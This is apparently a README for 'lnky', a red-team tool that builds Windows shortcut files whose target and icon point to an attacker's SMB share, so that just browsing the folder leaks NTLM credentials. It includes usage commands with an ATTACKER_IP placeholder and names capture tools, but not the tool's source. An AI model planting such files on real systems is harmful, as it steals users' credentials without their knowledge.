## Description

`lnky` creates specially crafted `.lnk` files that trigger NTLM authentication when a user simply browses a directory containing them.

This happens because Windows automatically attempts to resolve:

* The shortcut target path
* The icon location

Both are set to a remote UNC path (`\\attacker\share\...`), forcing authentication to the attacker's SMB server.

The tool is provided in two versions:

* Python (cross-platform)
* PowerShell (native Windows)

## Features

* Cross-platform LNK generation (Python version)
* Native Windows implementation (PowerShell version)
* Forces NTLM authentication via UNC paths
* No user interaction required (triggered on directory browse)
* Randomized paths (Python) to bypass icon caching
* Simple and consistent CLI usage

## Usage

### Python

```
python3 lnky.py -lhost <ATTACKER_IP> -name <filename> [-o output_dir]
```

### PowerShell version (Windows)
```
.\lnky.ps1 -LHOST <ATTACKER_IP> -Name <filename> [-Output <dir>]
```
## How it works

1. The LNK file is created with:

   * Target path → \attacker\share\file
   * Icon path → remote SMB location

2. When a user browses the folder:

   * Windows attempts to resolve these paths
   * An NTLM authentication request is sent automatically

3. The attacker can capture credentials using tools like:

   * Responder
   * Inveigh

## Notes

* Simply viewing the directory containing the `.lnk` file can trigger authentication
* No need to open or execute the file
* Behavior depends on Windows Explorer resolving remote paths

## Disclaimer

This tool is intended for authorized security testing and educational purposes only.

Do not use this tool on systems you do not own or have explicit permission to test.


